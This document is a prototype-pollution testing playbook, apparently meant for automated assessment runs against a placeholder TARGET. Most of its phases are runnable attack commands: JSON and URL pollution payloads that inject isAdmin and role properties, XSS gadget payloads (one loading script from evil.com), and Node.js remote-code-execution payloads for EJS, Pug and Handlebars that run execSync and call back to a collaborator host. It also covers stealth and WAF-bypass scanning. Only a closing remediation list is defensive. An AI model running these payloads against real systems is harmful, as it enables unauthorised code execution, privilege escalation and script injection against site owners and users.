# JavaScript Prototype Pollution

## Overview
Prototype pollution is a vulnerability class specific to JavaScript where an attacker can inject properties into global object prototypes (Object.prototype) through unsafe merge, clone, or extend operations. When a property is set on Object.prototype, it becomes available on every JavaScript object in the runtime. This can lead to denial of service, property injection, cross-site scripting, and in Node.js environments, remote code execution via gadget chains. This playbook covers detection in both client-side (browser) and server-side (Node.js) applications.

## Prerequisites

```bash
# Tools and setup needed
node --version
npm --version
curl --version
ffuf -V
nuclei -version
pip install requests
# PPScan, ppmap, or manual testing
git clone https://github.com/aarsaputra/ppmap-proto-pollution.git /opt/ppmap 2>/dev/null
(cd /opt/ppmap && pip install -r requirements.txt 2>/dev/null || true)
```

---

## Phase 1: Identify Merge/Extend/Clone Functions

```bash
# Discover JavaScript files loaded by the target application
curl -s "https://TARGET/" | grep -oE 'src="[^"]*\.js[^"]*"' | \
  sed 's/src="//;s/"//' | sort -u | tee /workspace/output/TARGET_js_files.txt

# Download and analyze JavaScript for vulnerable patterns
while read jsfile; do
  # Handle relative URLs
  if [[ "$jsfile" == /* ]]; then
    URL="https://TARGET$jsfile"
  elif [[ "$jsfile" != http* ]]; then
    URL="https://TARGET/$jsfile"
  else
    URL="$jsfile"
  fi
  curl -s "$URL" >> /workspace/output/TARGET_js_combined.txt
done < /workspace/output/TARGET_js_files.txt

# Search for dangerous merge/extend patterns
grep -nE "\.merge\(|\.extend\(|\.defaultsDeep\(|\.assign\(|Object\.assign\(|deepCopy|deepMerge|deepExtend|\.clone\(|lodash|underscore|jquery\.extend" \
  /workspace/output/TARGET_js_combined.txt | \
  tee /workspace/output/TARGET_pp_patterns.txt

# Check for known vulnerable library versions
grep -oE '(lodash|jquery|merge-deep|defaults-deep|deep-extend|mixin-deep|set-value|merge-objects)[@/][0-9.]+' \
  /workspace/output/TARGET_js_combined.txt | \
  tee /workspace/output/TARGET_pp_libraries.txt

# Check package.json if accessible (Node.js)
curl -s "https://TARGET/package.json" 2>/dev/null | python3 -c "
import sys, json
try:
    pkg = json.load(sys.stdin)
    deps = {**pkg.get('dependencies',{}), **pkg.get('devDependencies',{})}
    vuln_libs = ['lodash', 'merge', 'deep-extend', 'mixin-deep', 'set-value', 'defaults-deep']
    for lib, ver in deps.items():
        if any(v in lib.lower() for v in vuln_libs):
            print(f'POTENTIALLY VULNERABLE: {lib}@{ver}')
except:
    pass
" | tee /workspace/output/TARGET_pp_deps.txt
```

---

## Phase 2: Client-Side Prototype Pollution via URL Parameters

```bash
# Test for prototype pollution via query parameters and hash fragments
# Common payloads that set a marker property on Object.prototype

# Query parameter pollution
PAYLOADS=(
  '__proto__[polluted]=true'
  '__proto__.polluted=true'
  'constructor[prototype][polluted]=true'
  'constructor.prototype.polluted=true'
  '__proto__[toString]=polluted'
  '__proto__[polluted]=1&__proto__[isAdmin]=true'
)

for payload in "${PAYLOADS[@]}"; do
  echo "Testing: $payload"
  curl -s "https://TARGET/?${payload}" -o /dev/null -w "%{http_code}\n"
  curl -s "https://TARGET/api/search?query=test&${payload}" -o /dev/null -w "%{http_code}\n"
done | tee /workspace/output/TARGET_pp_url_tests.txt

# Hash fragment pollution (processed client-side)
# These must be tested in a browser or headless environment:
# https://TARGET/#__proto__[polluted]=true
# https://TARGET/#constructor[prototype][polluted]=true

# JSON body pollution
curl -s -X POST "https://TARGET/api/user/settings" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSIONTOKEN" \
  -d '{"__proto__":{"polluted":"true","isAdmin":true}}' | \
  tee /workspace/output/TARGET_pp_json_test.txt

curl -s -X POST "https://TARGET/api/user/settings" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSIONTOKEN" \
  -d '{"constructor":{"prototype":{"polluted":"true"}}}' | \
  tee -a /workspace/output/TARGET_pp_json_test.txt

# Nested property injection
curl -s -X PUT "https://TARGET/api/profile" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=SESSIONTOKEN" \
  -d '{"name":"test","__proto__":{"role":"admin","isAdmin":true}}' | \
  tee -a /workspace/output/TARGET_pp_json_test.txt
```

---

## Phase 3: Verify Pollution & Test Property Injection

```bash
# After pollution, check if injected property appears in API responses

# Check if isAdmin was injected into the user object
curl -s "https://TARGET/api/me" \
  -H "Cookie: session=SESSIONTOKEN" | python3 -c "
import sys, json
data = json.load(sys.stdin)
if data.get('isAdmin') or data.get('polluted') or data.get('role') == 'admin':
    print('VULNERABLE: Prototype pollution confirmed — injected property present')
    print(json.dumps(data, indent=2))
else:
    print('Properties not reflected in response (may still be polluted server-side)')
    print(json.dumps(data, indent=2))
" | tee /workspace/output/TARGET_pp_verify.txt

# Test if pollution persists across requests (server-side)
# First, pollute:
curl -s -X POST "https://TARGET/api/config" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"pptest":"polluted_value"}}'

# Then check from a different endpoint:
curl -s "https://TARGET/api/debug" | grep -i "pptest\|polluted_value" | \
  tee -a /workspace/output/TARGET_pp_verify.txt

# Test pollution via different content types
# x-www-form-urlencoded with bracket notation
curl -s -X POST "https://TARGET/api/update" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d '__proto__[polluted]=true&__proto__[isAdmin]=true' | \
  tee -a /workspace/output/TARGET_pp_verify.txt

# Multipart form data
curl -s -X POST "https://TARGET/api/update" \
  -F '__proto__[polluted]=true' \
  -F '__proto__[isAdmin]=true' | \
  tee -a /workspace/output/TARGET_pp_verify.txt
```

---

## Phase 4: Escalate to XSS via Client-Side Gadgets

```bash
# Prototype pollution can enable XSS through JavaScript library gadgets
# that read properties from objects and insert them into the DOM

# Gadget: jQuery ($.extend reads from prototype)
# If jQuery uses innerHTML with polluted properties:
curl -s "https://TARGET/?__proto__[innerHTML]=<img/src/onerror=alert(document.domain)>" -o /dev/null

# Gadget: Lodash template
# Pollute sourceURL to inject into eval:
curl -s "https://TARGET/?__proto__[sourceURL]=x%0aalert(1)///" -o /dev/null

# Gadget: Vue.js (template injection via prototype)
curl -s "https://TARGET/?__proto__[v-bind:class]=alert(1)" -o /dev/null

# Gadget: Sanitizer bypass — inject attributes that bypass DOMPurify
# data-* attributes or event handlers
curl -s "https://TARGET/?__proto__[data-custom]=injected&__proto__[onclick]=alert(1)" -o /dev/null

# Gadget: Script gadgets via prototype
# Pollute script src or data attributes
GADGET_PAYLOADS=(
  '__proto__[srcdoc]=<script>alert(document.domain)</script>'
  '__proto__[onload]=alert(1)'
  '__proto__[src]=//evil.com/xss.js'
  '__proto__[href]=javascript:alert(1)'
  '__proto__[formaction]=javascript:alert(1)'
  '__proto__[body]=<img/src/onerror=alert(1)>'
)

for gp in "${GADGET_PAYLOADS[@]}"; do
  echo "Testing gadget: $gp"
  curl -s "https://TARGET/?${gp}" -o /tmp/pp_gadget_resp.html
  grep -i "alert\|onerror\|javascript:" /tmp/pp_gadget_resp.html && \
    echo "POTENTIAL XSS GADGET: $gp" | tee -a /workspace/output/TARGET_pp_xss_gadgets.txt
done
```

---

## Phase 5: Escalate to RCE via Server-Side Gadgets (Node.js)

```bash
# In Node.js, prototype pollution can lead to RCE through specific gadgets

# Gadget 1: child_process.spawn/exec shell option
# If app later calls child_process with options from polluted object:
curl -s -X POST "https://TARGET/api/action" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"shell":"/proc/self/exe","argv0":"console.log(require(\"child_process\").execSync(\"id\").toString())//","NODE_OPTIONS":"--require /proc/self/cmdline"}}' | \
  tee /workspace/output/TARGET_pp_rce_test.txt

# Gadget 2: EJS template engine RCE
# Pollute outputFunctionName to inject code into template compilation
curl -s -X POST "https://TARGET/api/render" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"outputFunctionName":"x;process.mainModule.require(\"child_process\").execSync(\"curl http://COLLABORATOR/pp-rce\");//"}}' | \
  tee -a /workspace/output/TARGET_pp_rce_test.txt

# Gadget 3: Pug/Jade template engine
curl -s -X POST "https://TARGET/api/template" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"block":{"type":"Text","val":"x]));process.mainModule.require(\"child_process\").execSync(\"id\");//"}}}' | \
  tee -a /workspace/output/TARGET_pp_rce_test.txt

# Gadget 4: Handlebars template engine
curl -s -X POST "https://TARGET/api/data" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"allowedProtoMethods":{"trim":true},"main":"\n return Buffer.from(process.mainModule.require(\"child_process\").execSync(\"id\").toString())\n "}}' | \
  tee -a /workspace/output/TARGET_pp_rce_test.txt

# Gadget 5: Environment variable injection for child_process
curl -s -X POST "https://TARGET/api/settings" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"env":{"NODE_OPTIONS":"--require /proc/self/cmdline"},"shell":"node","execPath":"node"}}' | \
  tee -a /workspace/output/TARGET_pp_rce_test.txt

# DNS-based blind detection
curl -s -X POST "https://TARGET/api/merge" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"outputFunctionName":"x;process.mainModule.require(\"child_process\").execSync(\"nslookup pp-rce.COLLABORATOR\");//"}}'
echo "[*] Check DNS/HTTP callback for pp-rce confirmation"
```

---

## Phase 6: Automated Scanning with ppmap v4.4.2 Enterprise

ppmap is a Prototype Pollution Multi-Purpose Assessment Platform with 32 detection methods,
266+ payloads, 9 scanner tiers, and 15 CVE coverage. Source: aarsaputra/ppmap-proto-pollution.

### Scan Modes

```bash
# ┌─────────────────────────────────────────────────────────────────────────┐
# │ MODE 1: Quick PoC — fast, non-destructive jQuery PP confirmation       │
# │ Use: first check after whatweb detects jQuery on target                │
# └─────────────────────────────────────────────────────────────────────────┘
ppmap --poc "https://TARGET"

# ┌─────────────────────────────────────────────────────────────────────────┐
# │ MODE 2: Targeted Scan — scan specific URL(s), no crawling             │
# │ Use: when you already know the vulnerable endpoint from recon         │
# └─────────────────────────────────────────────────────────────────────────┘
ppmap --scan "https://TARGET/api/settings" "https://TARGET/api/profile" --no-crawl

# ┌─────────────────────────────────────────────────────────────────────────┐
# │ MODE 3: Full Scan — discovery + dedup + deep scan (most thorough)     │
# │ Use: complete assessment, runs endpoint discovery then attacks         │
# └─────────────────────────────────────────────────────────────────────────┘
ppmap --scan-full "https://TARGET" --max-depth 2 --max-endpoints 30

# ┌─────────────────────────────────────────────────────────────────────────┐
# │ MODE 4: Discovery Only — recon endpoints without attacking            │
# │ Use: safe endpoint enumeration during recon phase                     │
# └─────────────────────────────────────────────────────────────────────────┘
ppmap --discover "https://TARGET" --max-depth 2

# ┌─────────────────────────────────────────────────────────────────────────┐
# │ MODE 5: Burp Request Scan — authenticated scan from saved request     │
# │ Use: when testing authenticated endpoints with session cookies        │
# └─────────────────────────────────────────────────────────────────────────┘
ppmap --request /path/to/burp_request.txt
```

### Presets (Quick / Thorough / Stealth)

```bash
# Quick preset: 1 worker, headless, no WAF bypass (fastest)
ppmap --scan "https://TARGET" --preset quick

# Thorough preset: 10 workers, OOB enabled (most coverage)
ppmap --scan "https://TARGET" --preset thorough

# Stealth preset: 2 workers, 2s delay, rate=5/min, anti-detection (evasive)
ppmap --scan "https://TARGET" --preset stealth
```

### Pipeline Integration (from SABER recon output)

```bash
# From subfinder/httpx output (bulk bug bounty)
subfinder -d target.com -silent | httpx -silent | ppmap --scan --stdin --workers 10

# From target list file
ppmap --scan --list /workspace/output/TARGET_live_urls.txt --workers 5

# Multiple specific targets
ppmap --scan "https://target1.com" "https://target2.com" --no-crawl
```

### Stealth & WAF Bypass

```bash
# Stealth mode with proxy (through Burp/Caido)
ppmap --scan "https://TARGET" --stealth --delay 2 --proxy "http://127.0.0.1:8080"

# Rate-limited scan
ppmap --scan "https://TARGET" --rate-limit 30 --delay 1

# Disable specific test modules to reduce noise
ppmap --scan "https://TARGET" --disable-waf-bypass --disable-xss
```

### OOB/Blind Detection

```bash
# Enable Interact.sh Out-of-Band detection for blind PP
ppmap --scan "https://TARGET" --oob
```

### Advanced: Async Engine (Experimental)

```bash
# High-performance async scanning with 10 concurrent workers
ppmap --scan "https://TARGET" --async-scan --async-workers 10
```

### Output & Reporting

```bash
# Custom output directory and formats
ppmap --scan "https://TARGET" --output /workspace/output/TARGET_ppmap \
  --format json,html,csv,xml,md

# View interactive HTML report
open /workspace/output/TARGET_ppmap/report.html
```

### Detection Tiers (9 Total — All Automatic)

ppmap runs all tiers automatically during scan:

- Tier 0: jQuery PP (CVE-2019-11358), XSS, POST parameter PP
- Tier 1: Blind detection (JSON spaces overflow, status code override, OOB)
- Tier 2: Modern frameworks (React 19 Flight, SvelteKit, charset bypass)
- Tier 3: PortSwigger (fetch() API, defineProperty, child_process RCE)
- Tier 4: Evasion (constructor-based, sanitization bypass, deep chain fuzzing)
- Tier 5: Research (CORS header, third-party gadgets, storage API)
- Tier 6: CVE-specific (deep-merge, protobufjs, safe-eval, Blitz.js RCE)
- Tier 7: GraphQL PP (endpoint auto-detect, schema introspection, mutation PP)
- Tier 8: WebSocket PP (native WS, Socket.IO, Redux action injection)

### Nuclei Templates (Complementary)

```bash
# Run nuclei prototype pollution templates alongside ppmap
nuclei -u "https://TARGET" \
  -t /root/nuclei-templates/http/vulnerabilities/javascript/ \
  -tags prototype-pollution \
  -o /workspace/output/TARGET_nuclei_pp.txt

# Fuzz JSON endpoints for prototype pollution acceptance
ffuf -u "https://TARGET/api/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -X POST \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"pp_test":"1"}}' \
  -mc 200,201,204 \
  -o /workspace/output/TARGET_pp_fuzz.json
```

### Manual Verification (Fallback)

```bash
# Manual verification script
python3 -c "
import requests, json

target = 'https://TARGET'
endpoints = ['/api/settings', '/api/profile', '/api/config', '/api/update', '/api/merge']
headers = {'Content-Type': 'application/json', 'Cookie': 'session=SESSIONTOKEN'}

for ep in endpoints:
    try:
        # Attempt pollution
        r = requests.post(f'{target}{ep}', headers=headers,
                         json={'__proto__': {'pp_marker': 'polluted'}}, timeout=10, verify=False)
        # Check reflection
        r2 = requests.get(f'{target}/api/me', headers=headers, timeout=10, verify=False)
        if 'pp_marker' in r2.text or 'polluted' in r2.text:
            print(f'VULNERABLE: {ep} — pollution reflected in /api/me')
        else:
            print(f'TESTED: {ep} — status {r.status_code}, no reflection detected')
    except Exception as e:
        print(f'ERROR: {ep} — {e}')
" | tee /workspace/output/TARGET_pp_auto_scan.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Prototype Pollution
Severity: High (XSS escalation) / Critical (RCE escalation)
Entry Point: <URL parameter / JSON body / form data>
Affected Function: <merge / extend / deepCopy / etc.>
Gadget Chain: <EJS outputFunctionName / jQuery innerHTML / etc.>
Evidence:
  - /workspace/output/TARGET_pp_verify.txt (pollution confirmation)
  - /workspace/output/TARGET_pp_xss_gadgets.txt (XSS gadget identification)
  - /workspace/output/TARGET_pp_rce_test.txt (RCE attempt results)
  - /workspace/output/TARGET_nuclei_pp.txt (automated scan results)
Impact:
  - Property injection altering application logic
  - Cross-Site Scripting via DOM gadgets
  - Remote Code Execution on Node.js servers (via template engine gadgets)
Remediation:
  - Use Object.create(null) for key-value lookup objects
  - Freeze Object.prototype with Object.freeze(Object.prototype)
  - Validate and sanitize keys: reject __proto__, constructor, prototype
  - Use Map instead of plain objects for user-controlled data
  - Update vulnerable libraries (lodash >=4.17.12, jQuery >=3.4.0)
```
